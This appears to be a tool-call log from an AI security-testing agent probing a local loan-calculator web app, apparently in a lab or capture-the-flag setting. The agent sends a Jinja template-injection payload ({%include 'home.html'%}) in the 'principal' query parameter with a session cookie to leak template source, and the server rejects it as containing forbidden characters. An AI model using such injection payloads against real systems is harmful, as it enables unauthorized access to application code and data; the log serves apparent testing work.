# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-6
- **Identifier**: include_home_template_leak_sou
- **Call ID**: 3JDJwq3RTOeVEsGr1wGvutf0gJY

## Parameters

Parameter generation took **7.47s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "include_home_template_leak_source",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%include 'home.html'%}&payment=1&term=1",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "redirect-times": 0,
    "show-request": "no",
    "timeout": 10,
    "https": "auto"
  },
  "call_expectations": "~3s; if 200 with HTML template content then include works and may leak source; if 400 then filter blocked or value not numeric; if 500 then template not found or Jinja error reveals path"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%include 'home.html'%}&payment=1&term=1
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (323 bytes):
GET /total_loan_payments?principal=%7B%25include+%27home.html%27%25%7D&payment=1&term=1 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 179ns, connect: 500.748µs, server: 4.036991ms, total: 5.784784ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 56)
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-3161862778.txt
[info] response packet (310 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 05:12:37 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.
``````````

## STDERR

(empty)
